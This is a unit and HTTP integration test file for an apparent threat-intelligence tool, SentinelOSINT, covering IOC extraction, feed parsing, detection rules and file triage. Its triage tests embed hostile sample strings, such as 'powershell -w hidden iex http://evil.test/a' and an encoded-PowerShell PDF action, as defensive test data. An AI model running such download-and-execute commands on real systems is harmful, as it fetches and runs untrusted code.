"""
Automated unit & HTTP integration tests for SentinelOSINT.
"""

import base64
import json
import os
import sys
import tempfile
import threading
import unittest
import urllib.request
from http.server import ThreadingHTTPServer

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import collectors
import db
import osint_engine
import recon_tools
import server


SAMPLE_RSS = """<?xml version="1.0" encoding="UTF-8"?>
<rss version="2.0">
  <channel>
    <title>Test Security News</title>
    <item>
      <title>Critical Zero-Day CVE-2026-9999 Exploited by LockBit Ransomware</title>
      <link>https://example.com/news/1</link>
      <description><![CDATA[<p>Attackers actively exploiting CVE-2026-9999 in the wild.</p>]]></description>
      <pubDate>Sun, 20 Dec 2026 12:00:00 +0000</pubDate>
    </item>
  </channel>
</rss>"""

SAMPLE_ATOM = """<?xml version="1.0" encoding="UTF-8"?>
<feed xmlns="http://www.w3.org/2005/Atom">
  <title>Atom Sec Feed</title>
  <entry>
    <title>Supply Chain Attack Targets PyPI Packages</title>
    <link href="https://example.com/atom/1" rel="alternate"/>
    <summary>Malicious stealer found in typosquatted PyPI library.</summary>
    <updated>2026-12-20T15:30:00Z</updated>
  </entry>
</feed>"""


class TestOsintCore(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.NamedTemporaryFile(suffix=".db", delete=False)
        self.tmp.close()
        self.db_path = self.tmp.name
        db.init_db(self.db_path)

    def tearDown(self):
        for suffix in ("", "-wal", "-shm"):
            p = self.db_path + suffix
            if os.path.exists(p):
                os.unlink(p)

    def test_defang_refang_and_classify(self):
        self.assertEqual(osint_engine.defang("https://evil.example.com/a.exe"), "hxxps://evil[.]example[.]com/a.exe")
        self.assertEqual(osint_engine.refang("hxxps://evil[.]example[.]com/a.exe"), "https://evil.example.com/a.exe")
        self.assertEqual(osint_engine.classify_indicator("185[.]220[.]101[.]1"), ("185.220.101.1", "ip"))
        self.assertEqual(osint_engine.classify_indicator("cve-2024-3094"), ("CVE-2024-3094", "cve"))
        self.assertEqual(osint_engine.classify_indicator("e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855")[1], "sha256")

    def test_ioc_extractor(self):
        sample = (
            "Dropper hxxp://bad[.]domain[.]org/p.exe on 185[.]220[.]101[.]42 used CVE-2025-1111 "
            "and T1059.001. Hash: d41d8cd98f00b204e9800998ecf8427e. Contact test[@]bad[.]domain[.]org"
        )
        res = osint_engine.extract_iocs(sample)
        self.assertIn("185.220.101.42", res["ips"])
        self.assertIn("bad.domain.org", res["domains"])
        self.assertIn("http://bad.domain.org/p.exe", res["urls"])
        self.assertIn("d41d8cd98f00b204e9800998ecf8427e", res["md5"])
        self.assertIn("CVE-2025-1111", res["cves"])
        self.assertIn("T1059.001", res["mitre"])
        self.assertIn("test@bad.domain.org", res["emails"])

    def test_rss_and_atom_parsing(self):
        rss_items = collectors.parse_rss_or_atom(SAMPLE_RSS, "test_rss", "Test RSS")
        self.assertEqual(len(rss_items), 1)
        self.assertIn("CVE-2026-9999", rss_items[0]["cves"])
        self.assertIn("Ransomware", rss_items[0]["tags"])
        self.assertIn("Zero-Day", rss_items[0]["tags"])

        atom_items = collectors.parse_rss_or_atom(SAMPLE_ATOM, "test_atom", "Test Atom")
        self.assertEqual(len(atom_items), 1)
        self.assertIn("Supply Chain", atom_items[0]["tags"])

    def test_email_header_analyzer(self):
        raw = (
            "Received: from relay.bad.net (198.51.100.9) by mx.good.com; Sun, 20 Dec 2026 10:00:00 +0000\n"
            "Authentication-Results: mx.good.com; spf=fail; dkim=pass; dmarc=fail\n"
            "From: CEO <ceo@good.com>\n"
            "Reply-To: attacker@evil.xyz\n"
            "Return-Path: <bounce@spoof.biz>\n"
            "Subject: Wire Transfer\n"
        )
        res = osint_engine.analyze_email_headers(raw)
        self.assertEqual(res["auth"]["SPF"], "fail")
        self.assertEqual(res["auth"]["DKIM"], "pass")
        self.assertIn("198.51.100.9", res["extracted_ips"])
        self.assertTrue(any("Reply-To" in w for w in res["warnings"]))

    def test_stix21_and_csv_export(self):
        items = [
            {
                "value": "198.51.100.10",
                "ioc_type": "ip",
                "source": "ThreatFox",
                "malware": "Lumma",
                "threat_type": "botnet_cc",
                "confidence": 90,
                "first_seen": "2026-12-20T00:00:00Z",
                "tags": ["c2"],
                "reference": "",
            }
        ]
        stix = osint_engine.export_iocs_stix21(items)
        self.assertEqual(stix["type"], "bundle")
        self.assertEqual(len(stix["objects"]), 1)
        self.assertIn("ipv4-addr:value = '198.51.100.10'", stix["objects"][0]["pattern"])

        csv_out = osint_engine.export_iocs_csv(items, defanged=True)
        self.assertIn("198[.]51[.]100[.]10", csv_out)

    def test_db_persistence_and_settings_masking(self):
        db.update_settings({"virustotal_api_key": "abcdefghijklmnop"}, db_path=self.db_path)
        masked = db.get_settings(db_path=self.db_path, mask_secrets=True)
        self.assertEqual(masked["virustotal_api_key"], "abcd...mnop")
        self.assertEqual(masked["virustotal_api_key_configured"], "true")

        # Updating with masked value should preserve real secret
        db.update_settings({"virustotal_api_key": "abcd...mnop"}, db_path=self.db_path)
        raw = db.get_settings(db_path=self.db_path, mask_secrets=False)
        self.assertEqual(raw["virustotal_api_key"], "abcdefghijklmnop")

    def test_detection_rules_generator(self):
        rules = recon_tools.generate_detection_rules(
            ["185.220.101.42", "evil.example.org", "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"],
            rule_name="Test_Campaign",
        )
        self.assertIn("185.220.101.42", rules["sigma"])
        self.assertIn("rule Test_Campaign", rules["yara"])
        self.assertIn("dest_ip IN", rules["splunk"])
        self.assertIn("DeviceNetworkEvents", rules["kql"])
        self.assertIn("destination.ip:", rules["elastic"])
        self.assertIn("alert ip any any -> 185.220.101.42", rules["suricata"])

    def test_static_file_triage_and_murmurhash(self):
        pdf_payload = b"%PDF-1.7\n/Author (EvilAuthor)\n/OpenAction /JavaScript powershell -enc AAAA http://bad.test/a.exe\n"
        res = recon_tools.triage_file_bytes("invoice.pdf", pdf_payload, db_path=self.db_path)
        self.assertIn("PDF", res["file_type"])
        self.assertEqual(res["pdf_metadata"].get("Author"), "EvilAuthor")
        self.assertTrue(any("PDF JavaScript" in f for f in res["suspicious_findings"]))
        self.assertIn("http://bad.test/a.exe", res["embedded_iocs"]["urls"])

        mmh = recon_tools.shodan_favicon_hash(b"test-icon-bytes")
        self.assertIsInstance(mmh, int)

    def test_mitre_alerts_tor_drop_and_brief(self):
        m = recon_tools.search_mitre(q="PowerShell")
        self.assertTrue(any(t["id"] == "T1059.001" for t in m["techniques"]))

        # Tor & Spamhaus DROP checks
        db.upsert_iocs(
            [
                {"id": "tor1", "value": "198.51.100.5", "ioc_type": "ip", "source": "TorExit", "first_seen": "2026-12-20T00:00:00Z"},
                {"id": "drp1", "value": "203.0.113.0/24", "ioc_type": "cidr", "source": "SpamhausDROP", "first_seen": "2026-12-20T00:00:00Z"},
            ],
            db_path=self.db_path,
        )
        self.assertTrue(db.check_ip_special_lists("198.51.100.5", db_path=self.db_path)["tor_exit"])
        self.assertEqual(db.check_ip_special_lists("203.0.113.99", db_path=self.db_path)["spamhaus_drop"], "203.0.113.0/24")

        # Keyword alert evaluation
        db.upsert_ransomware_victims(
            [{"id": "r1", "victim_name": "Acme Corp", "group_name": "Akira", "sector": "Tech", "country": "US", "published": "2026-12-20T00:00:00Z"}],
            db_path=self.db_path,
        )
        db.add_alert_rule({"name": "Acme Watch", "keyword": "acme", "scope": "all", "severity": "CRITICAL"}, db_path=self.db_path)
        ev = recon_tools.evaluate_all_alert_rules(db_path=self.db_path, dispatch_webhooks=False)
        self.assertEqual(ev["new_hits"], 1)
        hits = db.list_alert_hits(db_path=self.db_path)
        self.assertEqual(len(hits), 1)

        # Daily Threat Brief
        md = recon_tools.generate_daily_brief(fmt="markdown", db_path=self.db_path)
        self.assertIn("SentinelOSINT Daily Threat Intelligence Brief", md)
        html_b = recon_tools.generate_daily_brief(fmt="html", db_path=self.db_path)
        self.assertIn("<html>" if "<html>" in html_b else "<html lang=", html_b)


class TestHttpServer(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.NamedTemporaryFile(suffix=".db", delete=False)
        cls.tmp.close()
        cls.orig_db = db.DB_PATH
        db.DB_PATH = cls.tmp.name
        db.init_db(db.DB_PATH)
        cls.httpd = ThreadingHTTPServer(("127.0.0.1", 0), server.SentinelHandler)
        cls.port = cls.httpd.server_address[1]
        cls.thread = threading.Thread(target=cls.httpd.serve_forever, daemon=True)
        cls.thread.start()

    @classmethod
    def tearDownClass(cls):
        cls.httpd.shutdown()
        cls.httpd.server_close()
        db.DB_PATH = cls.orig_db
        for suffix in ("", "-wal", "-shm"):
            p = cls.tmp.name + suffix
            if os.path.exists(p):
                os.unlink(p)

    def _req(self, path, method="GET", payload=None):
        url = f"http://127.0.0.1:{self.port}{path}"
        data = json.dumps(payload).encode("utf-8") if payload is not None else None
        headers = {"Content-Type": "application/json"} if data else {}
        req = urllib.request.Request(url, data=data, headers=headers, method=method)
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status, resp.read().decode("utf-8")

    def test_api_end_to_end(self):
        st, body = self._req("/api/health")
        self.assertEqual(st, 200)
        self.assertEqual(json.loads(body)["status"], "ok")

        # Static UI served
        st, html = self._req("/")
        self.assertEqual(st, 200)
        self.assertIn("SentinelOSINT", html)

        # Import IOCs via API
        st, body = self._req(
            "/api/iocs/import",
            method="POST",
            payload={"source": "UnitTest", "malware": "TestRAT", "text": "C2 at 203[.]0[.]113[.]77 and hxxp://mal[.]test/a"},
        )
        self.assertEqual(st, 200)
        self.assertGreaterEqual(json.loads(body)["imported"], 2)

        # Query & export STIX
        st, body = self._req("/api/iocs/export?format=stix")
        self.assertEqual(st, 200)
        bundle = json.loads(body)
        self.assertEqual(bundle["type"], "bundle")
        self.assertGreaterEqual(len(bundle["objects"]), 2)

        # Watchlist CRUD
        st, body = self._req(
            "/api/watchlist",
            method="POST",
            payload={"item_type": "ioc", "indicator": "203.0.113.77", "title": "Suspect C2", "tlp": "TLP:AMBER"},
        )
        self.assertEqual(st, 201)
        wid = json.loads(body)["id"]

        st, body = self._req(f"/api/watchlist/{wid}", method="DELETE")
        self.assertEqual(st, 200)
        self.assertTrue(json.loads(body)["deleted"])

        # v2 endpoints: MITRE, Detection Rules, File Triage, Alert Rules, Daily Brief
        st, body = self._req("/api/mitre?q=T1486")
        self.assertEqual(st, 200)
        self.assertTrue(len(json.loads(body)["techniques"]) >= 1)

        st, body = self._req(
            "/api/tools/detection-rules",
            method="POST",
            payload={"indicators": ["198.51.100.77", "evil.test"], "rule_name": "API_Test"},
        )
        self.assertEqual(st, 200)
        self.assertIn("rule API_Test", json.loads(body)["yara"])

        st, body = self._req(
            "/api/tools/file-triage",
            method="POST",
            payload={"filename": "drop.ps1", "content_b64": base64.b64encode(b"powershell -w hidden iex http://evil.test/a").decode()},
        )
        self.assertEqual(st, 200)
        self.assertTrue(len(json.loads(body)["suspicious_findings"]) >= 1)

        st, body = self._req("/api/alerts/rules", method="POST", payload={"name": "TestRule", "keyword": "mal.test"})
        self.assertEqual(st, 201)

        st, body = self._req("/api/brief?format=html")
        self.assertEqual(st, 200)
        self.assertIn("Daily Threat Intelligence Brief", body)


if __name__ == "__main__":
    unittest.main()
